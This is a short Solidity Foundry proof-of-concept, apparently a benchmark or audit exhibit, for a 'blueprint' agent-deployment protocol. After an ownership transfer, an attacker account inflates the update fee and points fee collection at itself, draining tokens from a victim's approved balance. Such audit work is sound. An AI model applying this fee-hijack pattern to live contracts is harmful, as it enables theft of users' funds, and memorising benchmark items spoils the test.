// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9004_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup(victim);

        bytes32 pid = keccak256("proj-l02");
        bytes32 reqId;
        vm.startPrank(victim);
        reqId = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));
        vm.stopPrank();

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        blueprint.transferOwnership(attacker);

        uint256 cost = 100e18;
        vm.startPrank(attacker);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), cost);
        blueprint.setFeeCollectionWalletAddress(attacker);
        vm.stopPrank();

        uint256 beforeBal = mockToken.balanceOf(attacker);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), pid, reqId, "newconfig");

        uint256 afterBal = mockToken.balanceOf(attacker);
        assertEq(afterBal - beforeBal, cost, "attacker did not receive inflated update fee");
    }

    function _setup(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
